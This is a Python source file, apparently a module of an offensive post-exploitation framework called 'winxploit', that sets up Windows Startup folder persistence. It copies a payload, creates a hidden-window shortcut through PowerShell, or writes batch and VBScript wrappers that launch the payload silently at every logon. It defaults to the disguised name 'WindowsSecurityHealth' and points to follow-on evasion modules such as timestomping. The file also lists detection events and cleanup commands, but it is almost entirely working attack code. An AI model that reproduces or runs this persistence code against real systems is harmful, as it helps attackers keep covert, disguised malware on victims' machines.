"""
winxploit.modules.persistence.startup_folder - Startup Folder Persistence
==========================================================================

Establishes persistence by placing a binary, shortcut (.lnk), or script
in the Windows Startup folder.  Items in this folder are automatically
executed at user logon.

**Mechanism**: Windows Explorer launches every file in the Startup folder
when a user logs on interactively.

Paths:
    - Per-user:  ``%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup``
    - All users: ``%ProgramData%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup``

OPSEC considerations:
    - **LOW** (opsec): Startup folder contents are trivially discoverable by
      any user browsing the folder or running Autoruns.  However, the
      mechanism is simple and reliable.  This is one of the simplest yet
      most effective persistence techniques.
    - File creation events are logged (Sysmon Event ID 11).
    - EDR products commonly monitor Startup folder writes.
    - Most EDR and AV products will flag files dropped into Startup folders.

Detection surface:
    - Sysmon Event ID 11 (file creation in Startup folder)
    - Sysmon Event ID 1  (process creation at logon)
    - Visible in Autoruns and Explorer
    - Folder path is well-known and easily enumerable

Prerequisites:
    - Per-user Startup: any user-level session.
    - All-users Startup: local Administrator access.

MITRE ATT&CK: T1547.001 (Boot or Logon Autostart Execution: Registry
               Run Keys / Startup Folder)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_USER_STARTUP = (
    r"%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"
)
_ALL_USERS_STARTUP = (
    r"%ProgramData%\Microsoft\Windows\Start Menu\Programs\Startup"
)

# PowerShell shortcut creation script
_PS_CREATE_SHORTCUT = (
    "$ws = New-Object -ComObject WScript.Shell; "
    "$lnk = $ws.CreateShortcut('{lnk_path}'); "
    "$lnk.TargetPath = '{target}'; "
    "{args_line}"
    "$lnk.WindowStyle = 7; "
    "$lnk.Save(); "
    "Write-Output 'SHORTCUT_CREATED'"
)

_PAYLOAD_EXTENSIONS = {
    "binary": ".exe",
    "shortcut": ".lnk",
    "bat_script": ".bat",
    "vbs_script": ".vbs",
}


class StartupFolderPersistence(BaseModule):
    """Establish persistence via the Windows Startup folder.

    Drops a binary, shortcut (.lnk), batch script (.bat), or VBScript
    (.vbs) into the per-user or all-users Startup folder.  The item
    executes at every interactive logon.

    Workflow:
        1. Resolve the Startup folder path.
        2. Validate folder accessibility and privileges.
        3. Sanitize all user-supplied inputs.
        4. Deploy the payload (copy binary, create shortcut, or write script).
        5. Verify the file was placed correctly.
        6. Record the artifact for cleanup.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/startup_folder"
    description = (
        "Drop a binary, shortcut, or script in the Windows Startup folder "
        "for execution at every user logon"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1547/001/",
        "https://docs.microsoft.com/en-us/windows/win32/shell/manage-startup-apps",
    ]
    mitre_attack = ["T1547.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "File creation in Startup folder (Sysmon Event ID 11)",
        "Process creation at logon (Sysmon Event ID 1)",
        "Visible in Autoruns and Explorer",
        "Monitored by most EDR products",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _file_deployed: bool
    _deployed_path: str

    def __init__(self) -> None:
        self._file_deployed = False
        self._deployed_path = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="PAYLOAD_PATH",
            description="Full path to the payload binary/script on the target",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="SHORTCUT_NAME",
            description="Name for the startup item (without extension)",
            option_type=OptionType.STRING,
            required=True,
            default="WindowsSecurityHealth",
        )
        self.register_option(
            name="ALL_USERS",
            description="Place in All Users Startup (requires admin)",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="PAYLOAD_TYPE",
            description="Type of file to place in Startup folder",
            option_type=OptionType.ENUM,
            required=True,
            default="shortcut",
            choices=["binary", "shortcut", "bat_script", "vbs_script"],
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for Startup folder persistence.

        Validates:
            1. Target is Windows.
            2. Startup folder exists and is writable.
            3. Administrator privileges for All Users.
        """
        all_users = self.get_option("ALL_USERS")

        try:
            stdout, _, rc = await self._exec(session, "ver")
            if rc != 0 or "windows" not in stdout.lower():
                return CheckResult.not_vulnerable(
                    details="Target does not appear to be Windows"
                )

            if all_users:
                is_admin = await self._is_admin(session)
                if not is_admin:
                    return CheckResult.not_vulnerable(
                        details=(
                            "All Users Startup folder requires Administrator "
                            "privileges"
                        )
                    )

            # Test folder access
            startup_dir = _ALL_USERS_STARTUP if all_users else _USER_STARTUP
            stdout, _, rc = await self._exec(
                session, f'dir "{startup_dir}" 2>nul'
            )
            if rc != 0:
                return CheckResult.not_vulnerable(
                    details=f"Cannot access Startup folder: {startup_dir}"
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"Startup folder accessible at {startup_dir}"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Deploy the payload to the Startup folder.

        Steps:
            1. Resolve the Startup folder path.
            2. Sanitize all user-supplied inputs.
            3. Create the appropriate file type (binary copy, shortcut,
               batch script, or VBScript).
            4. Verify the file was placed.
            5. Record the artifact.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- Startup Folder")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        payload_path = self.get_option("PAYLOAD_PATH")
        shortcut_name = self.get_option("SHORTCUT_NAME")
        all_users = self.get_option("ALL_USERS")
        payload_type = str(self.get_option("PAYLOAD_TYPE")).lower()

        # Sanitize user-supplied inputs
        try:
            payload_path = sanitize_command_arg(payload_path)
            shortcut_name = sanitize_command_arg(shortcut_name)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input sanitization failed: {exc}"
            )

        startup_dir = _ALL_USERS_STARTUP if all_users else _USER_STARTUP
        extension = _PAYLOAD_EXTENSIONS.get(payload_type, ".lnk")
        dest_filename = f"{shortcut_name}{extension}"
        dest_path = f"{startup_dir}\\{dest_filename}"

        output_lines.append(f"[*] Payload source  : {payload_path}")
        output_lines.append(f"[*] Startup folder  : {startup_dir}")
        output_lines.append(f"[*] Destination     : {dest_path}")
        output_lines.append(f"[*] Payload type    : {payload_type}")
        output_lines.append(f"[*] All users       : {all_users}")
        output_lines.append("")

        try:
            # Admin check for all users
            if all_users:
                output_lines.append(
                    "[*] Verifying Administrator privileges for All Users Startup ..."
                )
                is_admin = await self._is_admin(session)
                if not is_admin:
                    return ModuleResult.failure(
                        error="All Users Startup requires Administrator privileges",
                        output="\n".join(output_lines),
                    )
                output_lines.append("[+] Administrator privileges confirmed")
                output_lines.append("")

            # Deploy based on payload type
            if payload_type == "binary":
                output_lines.append("[*] Copying binary to Startup folder ...")
                stdout, stderr, rc = await self._exec(
                    session,
                    f'copy /y "{payload_path}" "{dest_path}"',
                )
                if rc != 0:
                    error_detail = stderr.strip() or stdout.strip()
                    return ModuleResult.failure(
                        error=f"Failed to copy binary: {error_detail}",
                        output="\n".join(output_lines),
                    )
                output_lines.append(f"[+] Binary copied to {dest_path}")

            elif payload_type == "shortcut":
                output_lines.append("[*] Creating shortcut (.lnk) in Startup folder ...")
                # Expand the startup directory path first
                stdout, _, rc = await self._exec(
                    session,
                    f'powershell.exe -NoProfile -Command "'
                    f"[Environment]::ExpandEnvironmentVariables('{startup_dir}')\"",
                )
                expanded_dir = stdout.strip() if rc == 0 and stdout.strip() else startup_dir
                lnk_path = f"{expanded_dir}\\{dest_filename}"

                ps_script = _PS_CREATE_SHORTCUT.format(
                    lnk_path=lnk_path.replace("'", "''"),
                    target=payload_path.replace("'", "''"),
                    args_line="",
                )
                stdout, stderr, rc = await self._run_ps(session, ps_script)
                if "SHORTCUT_CREATED" not in stdout:
                    error_detail = stderr.strip() or stdout.strip()
                    return ModuleResult.failure(
                        error=f"Failed to create shortcut: {error_detail}",
                        output="\n".join(output_lines),
                    )
                dest_path = lnk_path
                output_lines.append(f"[+] Shortcut created: {lnk_path}")

            elif payload_type == "bat_script":
                output_lines.append("[*] Writing batch script to Startup folder ...")
                # Expand path
                stdout, _, rc = await self._exec(
                    session,
                    f'powershell.exe -NoProfile -Command "'
                    f"[Environment]::ExpandEnvironmentVariables('{startup_dir}')\"",
                )
                expanded_dir = stdout.strip() if rc == 0 and stdout.strip() else startup_dir
                script_path = f"{expanded_dir}\\{dest_filename}"

                # Create a simple batch wrapper
                batch_content = (
                    f'@echo off\r\n'
                    f'start "" /b "{payload_path}"\r\n'
                    f'exit /b 0\r\n'
                )
                # Write using PowerShell to handle path escaping
                ps_write = (
                    f"Set-Content -Path '{script_path}' "
                    f"-Value @'\r\n{batch_content}\r\n'@ -Encoding ASCII; "
                    f"Write-Output 'SCRIPT_WRITTEN'"
                )
                stdout, stderr, rc = await self._run_ps(session, ps_write)
                if "SCRIPT_WRITTEN" not in stdout:
                    # Fallback: use echo redirection
                    write_cmd = (
                        f'(echo @echo off & echo start "" /b "{payload_path}" '
                        f'& echo exit /b 0) > "{script_path}"'
                    )
                    _, stderr, rc = await self._exec(session, write_cmd)
                    if rc != 0:
                        error_detail = stderr.strip()
                        return ModuleResult.failure(
                            error=f"Failed to write script: {error_detail}",
                            output="\n".join(output_lines),
                        )
                dest_path = script_path
                output_lines.append(f"[+] Batch script written: {script_path}")

            elif payload_type == "vbs_script":
                output_lines.append("[*] Writing VBScript to Startup folder ...")
                # Expand path
                stdout, _, rc = await self._exec(
                    session,
                    f'powershell.exe -NoProfile -Command "'
                    f"[Environment]::ExpandEnvironmentVariables('{startup_dir}')\"",
                )
                expanded_dir = stdout.strip() if rc == 0 and stdout.strip() else startup_dir
                script_path = f"{expanded_dir}\\{dest_filename}"

                # Create a VBScript wrapper that runs the payload hidden
                vbs_content = (
                    f'Set objShell = CreateObject("WScript.Shell")\r\n'
                    f'objShell.Run """{payload_path}""", 0, False\r\n'
                )
                ps_write = (
                    f"Set-Content -Path '{script_path}' "
                    f"-Value @'\r\n{vbs_content}\r\n'@ -Encoding ASCII; "
                    f"Write-Output 'VBS_WRITTEN'"
                )
                stdout, stderr, rc = await self._run_ps(session, ps_write)
                if "VBS_WRITTEN" not in stdout:
                    error_detail = stderr.strip() or stdout.strip()
                    return ModuleResult.failure(
                        error=f"Failed to write VBScript: {error_detail}",
                        output="\n".join(output_lines),
                    )
                dest_path = script_path
                output_lines.append(f"[+] VBScript written: {script_path}")

            else:
                return ModuleResult.failure(
                    error=f"Unknown payload type: {payload_type}",
                    output="\n".join(output_lines),
                )

            self._file_deployed = True
            self._deployed_path = dest_path
            output_lines.append("")

            # Record artifact
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=dest_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{dest_path}"',
                    description=(
                        f"Startup folder {payload_type}: {dest_filename} -> {payload_path}"
                    ),
                )
            )

            # Verify
            output_lines.append("[*] Verifying deployment ...")
            stdout, _, rc = await self._exec(
                session,
                f'if exist "{dest_path}" (echo EXISTS) else (echo MISSING)',
            )
            if "EXISTS" in stdout.upper():
                output_lines.append(f"[+] File verified at {dest_path}")
            else:
                output_lines.append(
                    "[!] Could not verify file (may still be deployed)"
                )
            output_lines.append("")

            # Summary
            scope = "All users" if all_users else "Current user only"
            output_lines.append("[*] Persistence summary:")
            output_lines.append(f"    File    : {dest_path}")
            output_lines.append(f"    Type    : {payload_type}")
            output_lines.append("    Trigger : user logon")
            output_lines.append(f"    Scope   : {scope}")
            output_lines.append(f"    Cleanup : del /f /q \"{dest_path}\"")
            output_lines.append("")
            output_lines.append("[*] Detection surface:")
            output_lines.append(
                "    - Sysmon Event ID 11 (file creation in Startup folder)"
            )
            output_lines.append(
                "    - Sysmon Event ID 1 (process creation at logon)"
            )
            output_lines.append(
                "    - Simple but effective; monitored by most EDR products"
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Startup folder persistence failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PERSISTENCE INSTALLED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": "startup_folder",
                "payload_path": payload_path,
                "destination": dest_path,
                "payload_type": payload_type,
                "all_users": all_users,
                "startup_folder": startup_dir,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1547.001"],
            next_recommended=[
                "persistence/registry_run",
                "persistence/dll_hijack",
                "evasion/timestomp",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the deployed file from the Startup folder.

        Returns ``True`` if the file was successfully deleted.
        """
        if not self._file_deployed or not self._deployed_path:
            return True

        try:
            _, _, rc = await self._exec(
                session, f'del /f /q "{self._deployed_path}"'
            )
            if rc == 0:
                self._file_deployed = False
                return True

            # Verify deletion
            stdout, _, _ = await self._exec(
                session,
                f'if exist "{self._deployed_path}" (echo EXISTS) else (echo GONE)',
            )
            if "GONE" in stdout.upper():
                self._file_deployed = False
                return True

            return False
        except Exception:
            return False

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _run_ps(
        self, session: Any, ps_script: str
    ) -> tuple[str, str, int]:
        """Execute a PowerShell script and return (stdout, stderr, rc)."""
        escaped = ps_script.replace('"', '\\"')
        cmd = f'powershell.exe -NoProfile -Command "{escaped}"'
        return await self._exec(session, cmd)

    async def _is_admin(self, session: Any) -> bool:
        """Return ``True`` if the session has Administrator access."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0:
            return False
        return (
            "S-1-5-32-544" in stdout
            and "high mandatory level" in stdout.lower()
        ) or "system mandatory level" in stdout.lower()
